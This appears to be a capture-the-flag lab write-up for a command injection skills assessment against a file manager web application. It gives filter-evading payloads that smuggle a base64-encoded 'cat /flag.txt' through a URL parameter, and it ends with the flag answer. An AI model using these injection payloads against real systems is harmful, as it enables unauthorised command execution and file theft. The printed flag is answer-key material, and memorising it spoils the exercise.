---
icon: shield-halved
noIndex: true
---


# Skills assessment

## Skills Assessment

You are contracted to perform a penetration test for a company, and through your pentest, you stumble upon an interesting file manager web application. As file managers tend to execute system commands, you are interested in testing for command injection vulnerabilities.

Use the various techniques presented in this module to detect a command injection vulnerability and then exploit it, evading any filters in place.

<details>

<summary>What is the content of '/flag.txt'?</summary>

{% code overflow="wrap" %}
```bash
/index.php?to=tmp%253bwhoami&from=2289228124.txt&finish=1&move=1
```
{% endcode %}

* Malicious request denied!

{% code overflow="wrap" %}
```bash
echo -n 'cat /flag.txt' | base64
```
{% endcode %}

* Y2F0IC9mbGFnLnR4dA==

{% code overflow="wrap" %}
```bash
/index.php?to=%0abash<<<$(base64%09-d<<<Y2F0IC9mbGFnLnR4dA==)&from=2289228124.txt&finish=1&move=1
```
{% endcode %}

* HTB{c0mm4nd3r\_1nj3c70r}

</details>
